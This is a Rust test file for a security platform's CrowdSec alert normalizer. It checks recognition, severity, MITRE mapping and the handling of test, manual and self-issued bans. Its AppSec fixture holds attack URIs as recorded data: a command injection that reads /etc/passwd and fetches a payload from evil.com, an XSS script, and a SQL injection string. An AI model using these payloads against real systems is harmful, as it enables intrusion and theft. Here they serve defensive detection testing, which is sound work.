//! CrowdSec's alerts, as its http notification plugin sends them (`CrowdSecNormalizer.test.ts`,
//! #11158): recognised among the formats the ingest sniffs, read into the event model - the
//! address CrowdSec blamed, the host, user and URL it went for, the decision it took - with a
//! severity and MITRE ATT&CK techniques from what the scenario detects, and told apart from what
//! is no detection of CrowdSec's: a person's ban, a Console's, a test, and OneUptime's own ban
//! coming back. Pinned against CrowdSec's own recorded payloads (`CrowdSecFixtures.ts`).

use crate::support::{attribute, read};
use chrono::{SecondsFormat, Utc};
use ou_security::connector_normalizers::crowdsec::{
    go_time_pattern_compiles, is_crowdsec_alert, is_detection, normalize, parse_crowdsec_time,
    read_crowdsec_alert_type, read_crowdsec_decisions, read_crowdsec_meta, CrowdSecAlertType,
    CrowdSecDecisionReading, CROWDSEC_ALERT_TYPE_ATTRIBUTE, CROWDSEC_EVENTS_KEPT_WHOLE,
    CROWDSEC_META_CONNECTION, CROWDSEC_ONEUPTIME_SCENARIO, CROWDSEC_VALUES_PER_KEY, PRODUCT_NAME,
    VENDOR_NAME,
};
use ou_security::event_normalizer::{
    extract_security_events_from_body, normalize_security_event, SecurityEventFormat,
};
use ou_security::log_parsers::helpers::content_hash_event_uid;
use ou_security::log_parsers::json::{parse, JsValue};
use ou_security::log_parsers::ocsf::OcsfSeverity;
use ou_security::normalized_event::NormalizedEvent;
use serde_json::{json, Value};

type TestResult = Result<(), Box<dyn std::error::Error>>;

/// The "full example of an Alert object list available in the go-template" on CrowdSec's
/// notification plugins page (crowdsec-docs, `local_api/notification_plugins/intro.md` at
/// 2b18b1b), byte for byte: what the http plugin's default format sends for an SSH brute force.
const DOCS_SSH_BF_NOTIFICATION: &str =
    include_str!("../fixtures/crowdsec/docs-ssh-bf-notification.json");

fn docs_notification() -> Value {
    serde_json::from_str(DOCS_SSH_BF_NOTIFICATION).unwrap_or(Value::Null)
}

/// The documented alert itself: the list's one alert.
fn docs_ssh_bf_alert() -> Value {
    docs_notification().get(0).cloned().unwrap_or(Value::Null)
}

const APPSEC_RCE_URI: &str = "/?x=A\";cat+/etc/passwd;wget+http://evil.com/payload";
const APPSEC_XSS_URI: &str = "/?x=A\"<script>alert(1)</script>";
const APPSEC_SQLI_URI: &str = "/?x=A\"+OR+\"1\"=\"1\"+union+select+\"fooobar\",\"foo";

fn appsec_event(time: &str, request_uuid: &str, rule_ids: &str, target_uri: &str) -> Value {
    json!({
        "meta": [
            { "key": "datasource_path", "value": "appsec" },
            { "key": "datasource_type", "value": "appsec" },
            { "key": "log_type", "value": "appsec-info" },
            { "key": "remediation_cmpt_ip", "value": "127.0.0.1" },
            { "key": "request_uuid", "value": request_uuid },
            { "key": "rule_ids", "value": rule_ids },
            { "key": "rule_name", "value": "native_rule:901340" },
            { "key": "service", "value": "appsec" },
            { "key": "source_ip", "value": "203.0.113.7" },
            { "key": "target_host", "value": "localhost" },
            { "key": "target_uri", "value": target_uri },
        ],
        "timestamp": time,
    })
}

/// The alert of CrowdSec's AppSec "Alert Inspection" walkthrough (`appsec/vpatch_crs.md`, v1.7),
/// as `cscli alerts list -o json` reads it back from LAPI: an event's time in Go's `String()`, a
/// context value a JSON list, a decision with its id and the time it has left. 203.0.113.7, a
/// documentation address, stands in for the one the page redacts.
fn appsec_outofband_alert() -> Value {
    let rce = "[901340 930120 932230 932235 932115 932160 942540 949110 980170]";
    let xss = "[901340 941100 941110 941160 941390 942100 949110 980170]";
    let sqli = "[901340 942100 942190 949110 980170]";
    json!({
        "capacity": 0,
        "created_at": "2025-08-22T09:39:51Z",
        "decisions": [{
            "duration": "3h57m38s",
            "id": 19719904,
            "origin": "crowdsec",
            "scenario": "crowdsecurity/crowdsec-appsec-outofband",
            "scope": "Ip",
            "simulated": false,
            "type": "ban",
            "value": "203.0.113.7",
        }],
        "events": [
            appsec_event("2025-08-22 09:39:50.326505724 +0000 UTC", "331f9426-3333-420a-bffa-ab953f44e329", rce, APPSEC_RCE_URI),
            appsec_event("2025-08-22 09:39:50.33919196 +0000 UTC", "69c72a65-e7e5-49fa-9253-bdbe6fca52c9", rce, APPSEC_RCE_URI),
            appsec_event("2025-08-22 09:39:50.352001523 +0000 UTC", "b7a95a56-a88e-4c89-b23b-2d3d06759af4", xss, APPSEC_XSS_URI),
            appsec_event("2025-08-22 09:39:50.365872595 +0000 UTC", "fbc41250-53e6-49d9-ab04-5f6ed2cc1793", xss, APPSEC_XSS_URI),
            appsec_event("2025-08-22 09:39:50.378905387 +0000 UTC", "d59825ff-268b-42ff-8e90-9e831a7f6a6b", sqli, APPSEC_SQLI_URI),
            appsec_event("2025-08-22 09:39:50.392514386 +0000 UTC", "d0dc6cab-0ef2-4e7d-9fd1-ab06091b23ea", sqli, APPSEC_SQLI_URI),
        ],
        "events_count": 6,
        "id": 2172,
        "kind": "crowdsec",
        "labels": null,
        "leakspeed": "0s",
        "machine_id": "5cf8aff523424fa68e9335f28fec409aIfHabI3W9GsKHzab",
        "message": "Ip 203.0.113.7 performed 'crowdsecurity/crowdsec-appsec-outofband' (6 events over 65.915093ms) at 2025-08-22 09:39:50.392681747 +0000 UTC",
        "meta": [
            { "key": "rules", "value": "[\"native_rule:901340\"]" },
            {
                "key": "target_uri",
                "value": serde_json::to_string(&[APPSEC_RCE_URI, APPSEC_XSS_URI, APPSEC_SQLI_URI]).unwrap_or_default(),
            },
        ],
        "remediation": true,
        "scenario": "crowdsecurity/crowdsec-appsec-outofband",
        "scenario_hash": "8e2a3ca4b1b3a7e61a2a3c0b4b6fa0cbe0b7f4a1d3c66e7a9f2e0d1c3b5a6f7e",
        "scenario_version": "0.6",
        "simulated": false,
        "source": { "ip": "203.0.113.7", "scope": "Ip", "value": "203.0.113.7" },
        "start_at": "2025-08-22T09:39:50Z",
        "stop_at": "2025-08-22T09:39:50Z",
        "uuid": "a0ad365a-ef08-4c18-af80-20cc02625c35",
    })
}

/// The generic alert `cscli notifications test` sends (`cmd/crowdsec-cli/clinotifications` at
/// v1.8.2), as `{{.|toJson}}` writes it: empty strings of Source left out.
fn notifications_test_alert() -> Value {
    json!({
        "capacity": 0,
        "created_at": "2026-11-28T10:00:00Z",
        "decisions": [{
            "duration": "4h",
            "origin": "cscli",
            "scenario": "test alert",
            "scope": "Ip",
            "type": "ban",
            "value": "10.10.10.10",
        }],
        "events": [],
        "events_count": 1,
        "labels": null,
        "leakspeed": "0",
        "message": "test alert",
        "scenario": "test alert",
        "scenario_hash": "",
        "scenario_version": "",
        "simulated": false,
        "source": { "ip": "10.10.10.10", "scope": "Ip", "value": "10.10.10.10" },
        "start_at": "2026-11-28T10:00:00Z",
        "stop_at": "2026-11-28T10:00:00Z",
    })
}

/// The alert `cscli decisions add --ip 198.51.100.23 --duration 24h` makes
/// (`clidecision/decisions.go` at v1.8.2), as a profile notifies it once LAPI gave it its machine
/// and uuid.
fn manual_decision_alert() -> Value {
    json!({
        "capacity": 0,
        "created_at": "2026-11-28T09:12:00Z",
        "decisions": [{
            "duration": "24h",
            "origin": "cscli",
            "scenario": "manual 'ban' from 'localhost'",
            "scope": "Ip",
            "type": "ban",
            "uuid": "1d4c1c8a-2f4e-4c55-9d0e-6f0f3c7b2a10",
            "value": "198.51.100.23",
        }],
        "events": [],
        "events_count": 1,
        "kind": "cscli",
        "labels": null,
        "leakspeed": "0",
        "machine_id": "localhost",
        "message": "manual 'ban' from 'localhost'",
        "remediation": true,
        "scenario": "manual 'ban' from 'localhost'",
        "scenario_hash": "",
        "scenario_version": "",
        "simulated": false,
        "source": { "ip": "198.51.100.23", "scope": "Ip", "value": "198.51.100.23" },
        "start_at": "2026-11-28T09:12:00Z",
        "stop_at": "2026-11-28T09:12:00Z",
        "uuid": "6b0e2f53-3c43-4a0c-9a66-6f2f1d0d8f4e",
    })
}

/// OneUptime's own ban, as a profile that notifies OneUptime sends it back.
fn oneuptime_ban(overrides: Value) -> Value {
    let mut alert = json!({
        "capacity": 0,
        "decisions": [{
            "duration": "23h59m58s",
            "origin": "cscli",
            "scenario": CROWDSEC_ONEUPTIME_SCENARIO,
            "scope": "Ip",
            "type": "ban",
            "value": "192.0.2.44",
        }],
        "events": [],
        "events_count": 1,
        "kind": "cscli",
        "leakspeed": "0",
        "machine_id": "oneuptime",
        "message": "OneUptime case CASE-12 until 2026-11-29 10:00 UTC",
        "meta": [
            { "key": CROWDSEC_META_CONNECTION, "value": "conn-1" },
            { "key": "oneuptime_block", "value": "block-1" },
            { "key": "oneuptime_ends", "value": "2026-11-29T10:00:00.000Z" },
        ],
        "remediation": true,
        "scenario": CROWDSEC_ONEUPTIME_SCENARIO,
        "scenario_hash": "",
        "scenario_version": "",
        "simulated": false,
        "source": { "ip": "192.0.2.44", "scope": "Ip", "value": "192.0.2.44" },
        "start_at": "2026-11-28T10:00:00Z",
        "stop_at": "2026-11-28T10:00:00Z",
        "uuid": "2bb6c7c6-6f71-4c3e-8a5f-5d6c1f0f2a3b",
    });
    if let (Some(alert), Some(overrides)) = (alert.as_object_mut(), overrides.as_object()) {
        for (key, value) in overrides {
            alert.insert(key.clone(), value.clone());
        }
    }
    alert
}

fn normalized(alert: &Value) -> NormalizedEvent {
    normalize(&read(alert))
}

fn alert_type(alert: &Value) -> CrowdSecAlertType {
    read_crowdsec_alert_type(&read(alert))
}

/// The alert with its first decision's `key` set to `value`.
fn with_first_decision(mut alert: Value, key: &str, value: &str) -> Value {
    if let Some(decision) = alert
        .get_mut("decisions")
        .and_then(|decisions| decisions.get_mut(0))
        .and_then(Value::as_object_mut)
    {
        decision.insert(key.to_string(), json!(value));
    }
    alert
}

fn set(mut alert: Value, key: &str, value: Value) -> Value {
    if let Some(object) = alert.as_object_mut() {
        object.insert(key.to_string(), value);
    }
    alert
}

fn without(mut alert: Value, key: &str) -> Value {
    if let Some(object) = alert.as_object_mut() {
        object.remove(key);
    }
    alert
}

fn iso_of(event: &NormalizedEvent) -> String {
    event.time.to_rfc3339_opts(SecondsFormat::Millis, true)
}

/// What the ingest's own normalizer makes of an event of a request.
fn ingested(
    event: &Value,
    format: Option<SecurityEventFormat>,
) -> ou_security::event_normalizer::NormalizedSecurityEvent {
    normalize_security_event("project", "service", event, format, 30, Some(0))
}

// ---------- CrowdSec alerts are recognised ----------

#[test]
fn every_recorded_crowdsec_payload_is_a_crowdsec_alert() {
    for alert in [
        docs_ssh_bf_alert(),
        appsec_outofband_alert(),
        notifications_test_alert(),
        manual_decision_alert(),
        oneuptime_ban(json!({})),
    ] {
        assert!(is_crowdsec_alert(&read(&alert)));
        // Sniffed as CrowdSec's by the ingest, with nothing named.
        let row = ingested(&alert, None);
        assert_eq!(row.vendor_name, VENDOR_NAME);
        assert!(row.attributes.contains_key(CROWDSEC_ALERT_TYPE_ATTRIBUTE));
    }
}

#[test]
fn a_crowdstrike_falcon_alert_which_has_a_scenario_too_is_not_one() {
    let falcon = json!({
        "composite_id": "92012896127c4a8236ba7601b886b0:ind:abc:123",
        "scenario": "NGAV",
        "severity": 21,
        "name": "PrewittPupAdwareSensorDetect-Lowest",
        "device": { "hostname": "LAPTOP-01", "local_ip": "10.0.0.4" },
    });
    assert!(!is_crowdsec_alert(&read(&falcon)));
    assert_ne!(ingested(&falcon, None).vendor_name, VENDOR_NAME);
}

#[test]
fn a_scenario_without_the_source_crowdsec_blames_or_without_a_bucket_field_is_not_one() {
    let mut no_scope = docs_ssh_bf_alert();
    if let Some(source) = no_scope.get_mut("source").and_then(Value::as_object_mut) {
        source.insert("scope".into(), json!(""));
    }
    assert!(!is_crowdsec_alert(&read(&no_scope)));
    assert!(!is_crowdsec_alert(&read(&without(
        docs_ssh_bf_alert(),
        "source"
    ))));
    assert!(!is_crowdsec_alert(&read(&json!({
        "scenario": "crowdsecurity/ssh-bf",
        "source": { "scope": "Ip", "value": "203.0.113.7" },
    }))));
    assert!(!is_crowdsec_alert(&read(&json!({
        "scenario": "", "source": {}, "leakspeed": "1s",
    }))));
}

#[test]
fn an_ocsf_or_udm_event_is_still_read_as_what_it_is() {
    let row = ingested(
        &json!({ "class_uid": 3002, "severity_id": 4, "scenario": "crowdsecurity/ssh-bf" }),
        None,
    );
    assert_eq!(row.class_uid, 3002);
    assert_ne!(row.vendor_name, VENDOR_NAME);
}

#[test]
fn the_format_can_be_named_crowdsec_in_any_case_or_crowdsec_alert() {
    for name in ["crowdsec", " CrowdSec ", "crowdsec-alert"] {
        assert_eq!(
            SecurityEventFormat::parse(name),
            Some(SecurityEventFormat::CrowdSec),
            "{name}"
        );
    }
}

#[test]
fn a_payload_sent_as_crowdsec_that_is_not_a_crowdsec_alert_is_read_as_any_json_is() {
    let row = ingested(
        &json!({ "message": "12 failed SSH logins", "src_ip": "203.0.113.9" }),
        Some(SecurityEventFormat::CrowdSec),
    );
    assert_ne!(row.vendor_name, VENDOR_NAME);
    assert_eq!(row.principal_ip, "203.0.113.9");
}

// ---------- the documented SSH brute force becomes a Detection Finding ----------

#[test]
fn as_a_detection_finding_crowdsec_made_medium_for_a_brute_force() {
    let event = normalized(&docs_ssh_bf_alert());
    assert_eq!(event.class_uid, 2004);
    assert_eq!(event.class_name, "Detection Finding");
    assert_eq!(event.category_name, "Findings");
    assert_eq!(event.activity_name, "Create");
    assert_eq!(event.severity_name, OcsfSeverity::Medium.as_str());
    assert_eq!(event.severity_id, OcsfSeverity::Medium.id());
    assert_eq!(event.vendor_name, VENDOR_NAME);
    assert_eq!(event.product_name, PRODUCT_NAME);
    assert_eq!(
        attribute(&event, CROWDSEC_ALERT_TYPE_ATTRIBUTE),
        Some("detection")
    );
    assert!(is_detection(&event));
}

#[test]
fn dated_when_the_bucket_overflowed_which_is_when_crowdsec_decided() {
    assert_eq!(
        iso_of(&normalized(&docs_ssh_bf_alert())),
        "2022-02-12T14:10:23.000Z"
    );
}

#[test]
fn named_by_its_scenario_and_the_hubs_name_for_it_with_its_mitre_technique_and_tactic() {
    let event = normalized(&docs_ssh_bf_alert());
    assert_eq!(event.rule_id, "crowdsecurity/ssh-bf");
    assert_eq!(event.rule_name, "SSH Bruteforce");
    assert_eq!(event.mitre_techniques, ["T1110"]);
    assert_eq!(event.mitre_tactics, ["TA0006"]);
}

#[test]
fn blames_the_address_crowdsec_banned_and_names_the_host_and_user_it_went_for() {
    let event = normalized(&docs_ssh_bf_alert());
    assert_eq!(event.principal_ip, "35.188.49.176");
    assert_eq!(event.target_host, "sd-126005");
    assert_eq!(event.target_user, "pascal");
    assert_eq!(event.principal_user, "");
    assert_eq!(event.status_name, "Blocked");
    assert_eq!(
        event.message,
        "SSH Bruteforce from 35.188.49.176 on sd-126005, banned for 4h"
    );
}

#[test]
fn its_observables_are_what_it_is_about() {
    let event = normalized(&docs_ssh_bf_alert());
    for value in ["35.188.49.176", "35.184.0.0/13", "sd-126005", "pascal"] {
        assert!(
            event.observables.iter().any(|kept| kept == value),
            "{value}"
        );
    }
}

#[test]
fn without_an_id_of_its_own_the_same_alert_sent_twice_is_one_event() {
    let event = normalized(&docs_ssh_bf_alert());
    assert_eq!(
        event.event_uid,
        content_hash_event_uid(&read(&docs_ssh_bf_alert()))
    );
    assert_eq!(normalized(&docs_ssh_bf_alert()).event_uid, event.event_uid);
}

#[test]
fn keeps_every_field_and_sums_up_its_events_a_key_at_a_time() {
    let event = normalized(&docs_ssh_bf_alert());
    for (key, value) in [
        (
            "scenario_hash",
            "4441dcff07020f6690d998b7101e642359ba405c2abb83565bbbdcee36de280f",
        ),
        ("crowdsec.scenario", "crowdsecurity/ssh-bf"),
        ("crowdsec.scenario_version", "0.1"),
        ("crowdsec.behavior", "bruteforce"),
        ("crowdsec.behavior_from", "hub"),
        (
            "crowdsec.machine_id",
            "4e1c7990a4af460a9c622d2c80a856334U2v5NbKX14uQKFa",
        ),
        ("crowdsec.source.as_name", "Google LLC"),
        ("crowdsec.source.as_number", "15169"),
        ("crowdsec.source.cn", "US"),
        ("crowdsec.source.range", "35.184.0.0/13"),
        ("crowdsec.decisions.0.type", "ban"),
        ("crowdsec.decisions.0.duration", "4h"),
        ("crowdsec.decisions.0.origin", "crowdsec"),
        ("crowdsec.events_count", "6"),
        ("crowdsec.events_kept", "6"),
        ("crowdsec.remediation", "true"),
        ("crowdsec.simulated", "false"),
        (
            "crowdsec.event.target_user",
            "pascal,pascal1,pascal2,pascal3,pascal4,pascal5",
        ),
        ("crowdsec.event.service", "ssh"),
        (
            "crowdsec.message",
            "Ip 35.188.49.176 performed 'crowdsecurity/ssh-bf' (6 events over 2s) at 2022-02-12 14:10:23 +0000 UTC",
        ),
    ] {
        assert_eq!(attribute(&event, key), Some(value), "{key}");
    }
}

#[test]
fn the_plugins_list_is_read_whole_by_the_ingests_normalizer_sniffed_or_named() -> TestResult {
    let event = normalized(&docs_ssh_bf_alert());
    let alerts = extract_security_events_from_body(&docs_notification())?;
    assert_eq!(alerts.len(), 1);
    let sniffed = ingested(&alerts[0], None);
    let named = ingested(&alerts[0], Some(SecurityEventFormat::CrowdSec));
    assert_eq!(sniffed.event_uid, event.event_uid);
    assert_eq!(named.message, event.message);
    // Stored as the connection stores it: its rule, its MITRE, its time and what it is.
    assert_eq!(
        (sniffed.class_uid, sniffed.rule_name.as_str()),
        (2004, "SSH Bruteforce")
    );
    assert_eq!(sniffed.mitre_techniques, ["T1110"]);
    assert_eq!(sniffed.time, "2022-02-12 14:10:23.000");
    assert_eq!(
        sniffed
            .attributes
            .get(CROWDSEC_ALERT_TYPE_ATTRIBUTE)
            .map(String::as_str),
        Some("detection")
    );
    Ok(())
}

// ---------- the documented AppSec alert, read back from LAPI ----------

#[test]
fn is_an_exploit_high_exploit_public_facing_application_initial_access() {
    let event = normalized(&appsec_outofband_alert());
    assert_eq!(event.severity_name, OcsfSeverity::High.as_str());
    assert_eq!(event.mitre_techniques, ["T1190"]);
    assert_eq!(event.mitre_tactics, ["TA0001"]);
    assert_eq!(
        event.rule_name,
        "Triggered multiple OutOfBand CrowdSec AppSec rules"
    );
}

#[test]
fn keeps_its_uuid_as_its_id_so_crowdsecs_copy_and_the_plugins_are_one() {
    assert_eq!(
        normalized(&appsec_outofband_alert()).event_uid,
        "crowdsec:a0ad365a-ef08-4c18-af80-20cc02625c35"
    );
}

#[test]
fn names_the_url_attacked_from_the_alerts_context() {
    let event = normalized(&appsec_outofband_alert());
    assert_eq!(event.target_resource, APPSEC_RCE_URI);
    assert_eq!(event.target_host, "localhost");
    let uris = [APPSEC_RCE_URI, APPSEC_XSS_URI, APPSEC_SQLI_URI].join(",");
    assert_eq!(
        attribute(&event, "crowdsec.context.target_uri"),
        Some(uris.as_str())
    );
    assert_eq!(
        attribute(&event, "crowdsec.context.rules"),
        Some("native_rule:901340")
    );
}

#[test]
fn keeps_an_events_go_slice_as_the_text_it_is_and_the_decisions_id() {
    let event = normalized(&appsec_outofband_alert());
    assert!(attribute(&event, "crowdsec.event.rule_ids")
        .unwrap_or_default()
        .contains("[901340 930120 932230"));
    assert_eq!(
        attribute(&event, "crowdsec.decisions.0.id"),
        Some("19719904")
    );
    assert_eq!(attribute(&event, "crowdsec.alert_id"), Some("2172"));
    assert_eq!(attribute(&event, "crowdsec.kind"), Some("crowdsec"));
}

#[test]
fn says_what_crowdsec_did_for_the_time_the_ban_had_left() {
    let event = normalized(&appsec_outofband_alert());
    assert_eq!(event.status_name, "Blocked");
    assert_eq!(
        event.message,
        "Triggered multiple OutOfBand CrowdSec AppSec rules from 203.0.113.7 on localhost, banned for 3h57m38s"
    );
    assert_eq!(iso_of(&event), "2025-08-22T09:39:50.000Z");
}

// ---------- what is no detection of CrowdSec's never reads as one ----------

#[test]
fn cscli_notifications_test_is_crowdsecs_test_informational() {
    let event = normalized(&notifications_test_alert());
    assert_eq!(
        attribute(&event, CROWDSEC_ALERT_TYPE_ATTRIBUTE),
        Some(CrowdSecAlertType::Test.as_str())
    );
    assert_eq!(event.severity_name, OcsfSeverity::Informational.as_str());
    assert!(event.mitre_techniques.is_empty());
    assert!(event.mitre_tactics.is_empty());
    assert_eq!(
        event.message,
        "CrowdSec's test notification (cscli notifications test), for 10.10.10.10"
    );
    assert_eq!(iso_of(&event), "2026-11-28T10:00:00.000Z");
    assert!(!is_detection(&event));
}

#[test]
fn a_persons_cscli_decision_is_a_manual_one() {
    let event = normalized(&manual_decision_alert());
    assert_eq!(
        attribute(&event, CROWDSEC_ALERT_TYPE_ATTRIBUTE),
        Some(CrowdSecAlertType::Manual.as_str())
    );
    assert_eq!(event.severity_name, OcsfSeverity::Informational.as_str());
    assert_eq!(
        event.message,
        "198.51.100.23 banned for 24h by hand in CrowdSec (manual 'ban' from 'localhost')"
    );
    assert_eq!(
        event.event_uid,
        "crowdsec:6b0e2f53-3c43-4a0c-9a66-6f2f1d0d8f4e"
    );
    assert_eq!(iso_of(&event), "2026-11-28T09:12:00.000Z");
}

#[test]
fn an_imported_decision_is_manual_too() {
    let imported = with_first_decision(
        without(manual_decision_alert(), "kind"),
        "origin",
        "cscli-import",
    );
    assert_eq!(alert_type(&imported), CrowdSecAlertType::Manual);
}

#[test]
fn a_decision_from_crowdsecs_console_is_the_consoles() {
    let console = set(manual_decision_alert(), "kind", json!("papi"));
    assert_eq!(alert_type(&console), CrowdSecAlertType::Console);

    let by_origin = with_first_decision(
        without(manual_decision_alert(), "kind"),
        "origin",
        "console",
    );
    assert_eq!(alert_type(&by_origin), CrowdSecAlertType::Console);
    assert_eq!(
        normalized(&by_origin).message,
        "198.51.100.23 banned for 24h from CrowdSec's Console (manual 'ban' from 'localhost')"
    );
}

#[test]
fn an_address_of_a_blocklist_crowdsec_pulls_is_the_blocklists() {
    for origin in ["CAPI", "lists"] {
        let listed =
            with_first_decision(without(manual_decision_alert(), "kind"), "origin", origin);
        assert_eq!(
            alert_type(&listed),
            CrowdSecAlertType::Blocklist,
            "{origin}"
        );
    }
    let capi = set(manual_decision_alert(), "kind", json!("capi"));
    assert_eq!(alert_type(&capi), CrowdSecAlertType::Blocklist);
}

#[test]
fn oneuptimes_own_ban_back_through_the_plugin_is_oneuptimes_by_its_scenario_its_meta_or_its_decision(
) {
    assert_eq!(
        alert_type(&oneuptime_ban(json!({}))),
        CrowdSecAlertType::OneUptime
    );
    assert_eq!(
        alert_type(&oneuptime_ban(
            json!({ "scenario": "renamed by a profile", "meta": [] })
        )),
        CrowdSecAlertType::OneUptime
    );
    assert_eq!(
        alert_type(&oneuptime_ban(
            json!({ "scenario": "renamed by a profile", "decisions": [] })
        )),
        CrowdSecAlertType::OneUptime
    );

    let event = normalized(&oneuptime_ban(json!({})));
    assert_eq!(event.severity_name, OcsfSeverity::Informational.as_str());
    assert!(event.mitre_techniques.is_empty());
    assert_eq!(
        event.message,
        "OneUptime's ban of 192.0.2.44 is held by CrowdSec: banned for 23h59m58s"
    );
    assert!(!is_detection(&event));
}

// ---------- what CrowdSec did, as the event's outcome ----------

#[test]
fn a_scenario_in_simulation_mode_applied_nothing() {
    let event = normalized(&set(docs_ssh_bf_alert(), "simulated", json!(true)));
    assert_eq!(event.status_name, "Logged");
    assert_eq!(
        event.message,
        "SSH Bruteforce from 35.188.49.176 on sd-126005 (simulation mode: nothing applied)"
    );
    assert_eq!(event.severity_name, OcsfSeverity::Medium.as_str());
}

#[test]
fn an_alert_no_profile_remediated_is_logged() {
    let event = normalized(&set(docs_ssh_bf_alert(), "decisions", json!([])));
    assert_eq!(event.status_name, "Logged");
    assert_eq!(
        event.message,
        "SSH Bruteforce from 35.188.49.176 on sd-126005"
    );
}

#[test]
fn a_captcha_is_a_challenge_and_a_custom_decision_another_outcome() {
    let captcha = normalized(&with_first_decision(docs_ssh_bf_alert(), "type", "captcha"));
    assert_eq!(captcha.status_name, "Challenge");
    assert!(captcha.message.contains("challenged for 4h"));

    let custom = normalized(&with_first_decision(
        docs_ssh_bf_alert(),
        "type",
        "throttle",
    ));
    assert_eq!(custom.status_name, "Other");
    assert!(custom.message.contains("given a throttle decision for 4h"));
}

#[test]
fn a_decision_read_back_after_it_ended_says_no_time_left() {
    let ended = with_first_decision(appsec_outofband_alert(), "duration", "-1m2s");
    assert_eq!(
        normalized(&ended).message,
        "Triggered multiple OutOfBand CrowdSec AppSec rules from 203.0.113.7 on localhost, banned"
    );
}

// ---------- the source CrowdSec blames ----------

#[test]
fn a_range_scenario_blames_the_address_in_it_and_keeps_the_range() {
    let event = normalized(&set(
        docs_ssh_bf_alert(),
        "source",
        json!({
            "ip": "203.0.113.9",
            "range": "203.0.113.0/24",
            "scope": "Range",
            "value": "203.0.113.0/24",
        }),
    ));
    assert_eq!(event.principal_ip, "203.0.113.9");
    for value in ["203.0.113.9", "203.0.113.0/24"] {
        assert!(
            event.observables.iter().any(|kept| kept == value),
            "{value}"
        );
    }
    assert!(event.message.contains("from 203.0.113.0/24"));
}

#[test]
fn an_address_given_only_as_the_sources_value_is_the_principal() {
    let value_only = set(
        docs_ssh_bf_alert(),
        "source",
        json!({ "scope": "Ip", "value": "198.51.100.77" }),
    );
    assert_eq!(normalized(&value_only).principal_ip, "198.51.100.77");
}

#[test]
fn a_scope_other_than_an_address_names_no_principal_address() {
    let event = normalized(&set(
        docs_ssh_bf_alert(),
        "source",
        json!({ "scope": "username", "value": "pascal" }),
    ));
    assert_eq!(event.principal_ip, "");
    assert!(event.message.contains("from pascal"));
}

#[test]
fn an_http_scenarios_host_is_the_one_it_targeted_and_its_port_and_address_when_the_logs_name_them()
{
    let event = normalized(&set(
        docs_ssh_bf_alert(),
        "events",
        json!([{
            "meta": [
                { "key": "target_fqdn", "value": "shop.example.com" },
                { "key": "machine", "value": "web-01" },
                { "key": "http_path", "value": "/wp-login.php" },
                { "key": "dst_ip", "value": "192.0.2.10" },
                { "key": "dst_port", "value": "443" },
            ],
            "timestamp": "2022-02-12T14:10:23Z",
        }]),
    ));
    assert_eq!(event.target_host, "shop.example.com");
    assert_eq!(event.target_resource, "/wp-login.php");
    assert_eq!(event.target_ip, "192.0.2.10");
    assert_eq!(event.target_port, 443);
}

#[test]
fn a_port_that_is_no_port_is_none() {
    let event = normalized(&set(
        docs_ssh_bf_alert(),
        "events",
        json!([{
            "meta": [{ "key": "dst_port", "value": "99999" }],
            "timestamp": "2022-02-12T14:10:23Z",
        }]),
    ));
    assert_eq!(event.target_port, 0);
}

// ---------- a bucket of many events ----------

#[test]
fn keeps_the_first_events_whole_and_sums_up_the_rest() {
    let events: Vec<Value> = (0..40)
        .map(|index| {
            json!({
                "meta": [
                    { "key": "source_ip", "value": "35.188.49.176" },
                    { "key": "target_user", "value": format!("user{index}") },
                ],
                "timestamp": "2022-02-12T14:10:23Z",
            })
        })
        .collect();
    let alert = set(
        set(docs_ssh_bf_alert(), "events", json!(events)),
        "events_count",
        json!(40),
    );
    let event = normalized(&alert);
    let kept = CROWDSEC_EVENTS_KEPT_WHOLE.to_string();
    assert_eq!(attribute(&event, "crowdsec.events_count"), Some("40"));
    assert_eq!(
        attribute(&event, "crowdsec.events_kept"),
        Some(kept.as_str())
    );
    assert_eq!(
        attribute(
            &event,
            &format!("events.{}.timestamp", CROWDSEC_EVENTS_KEPT_WHOLE - 1)
        ),
        Some("2022-02-12T14:10:23Z")
    );
    assert_eq!(
        attribute(
            &event,
            &format!("events.{CROWDSEC_EVENTS_KEPT_WHOLE}.timestamp")
        ),
        None
    );
    let users: Vec<&str> = attribute(&event, "crowdsec.event.target_user")
        .unwrap_or_default()
        .split(',')
        .collect();
    assert_eq!(users.len(), CROWDSEC_VALUES_PER_KEY);
    assert_eq!(users[0], "user0");
}

// ---------- CrowdSec's times ----------

fn time_of(value: Value) -> Option<String> {
    let value = parse(&value.to_string());
    parse_crowdsec_time(value.as_ref())
        .map(|time| time.to_rfc3339_opts(SecondsFormat::Millis, true))
}

#[test]
fn rfc_3339_to_the_nanosecond_and_with_an_offset() {
    assert_eq!(
        time_of(json!("2024-01-15T10:20:30.123456789Z")).as_deref(),
        Some("2024-01-15T10:20:30.123Z")
    );
    assert_eq!(
        time_of(json!("2022-02-12T14:10:23+02:00")).as_deref(),
        Some("2022-02-12T12:10:23.000Z")
    );
}

#[test]
fn gos_string_as_lapi_reads_an_event_back_in_any_zone() {
    assert!(go_time_pattern_compiles());
    for (text, iso) in [
        ("2022-02-12 14:10:23 +0000 UTC", "2022-02-12T14:10:23.000Z"),
        (
            "2025-08-22 09:39:50.326505724 +0000 UTC",
            "2025-08-22T09:39:50.326Z",
        ),
        (
            "2022-02-12 14:10:23.5 +0200 CEST",
            "2022-02-12T12:10:23.500Z",
        ),
        (
            "2026-11-28 10:00:00.000000001 +0000 UTC m=+12.000000001",
            "2026-11-28T10:00:00.000Z",
        ),
    ] {
        assert_eq!(time_of(json!(text)).as_deref(), Some(iso), "{text}");
    }
}

#[test]
fn nothing_that_is_no_time() {
    for value in [
        json!(""),
        json!("soon"),
        json!(12),
        json!(null),
        json!("0001-01-01T00:00:00Z"),
    ] {
        assert_eq!(time_of(value.clone()), None, "{value}");
    }
    assert_eq!(parse_crowdsec_time(None), None);
}

#[test]
fn an_alert_with_no_time_is_placed_when_it_arrives() {
    let timeless = without(without(docs_ssh_bf_alert(), "stop_at"), "start_at");
    let before = Utc::now();
    assert!(normalized(&timeless).time >= before);
}

// ---------- CrowdSec's key/value meta ----------

#[test]
fn reads_a_context_values_json_list_each_value_once() {
    let list = parse(
        &json!([
            { "key": "target_uri", "value": "[\"/a\",\"/b\",\"/a\"]" },
            { "key": "target_uri", "value": "/c" },
            { "key": "status", "value": 403 },
            { "key": "flag", "value": true },
            { "key": "go_slice", "value": "[1 2 3]" },
            { "key": "", "value": "dropped" },
            { "value": "no key" },
            "not an item",
        ])
        .to_string(),
    );
    let meta = read_crowdsec_meta(list.as_ref());
    let of = |key: &str| -> Vec<String> {
        meta.iter()
            .find(|(kept, _)| kept == key)
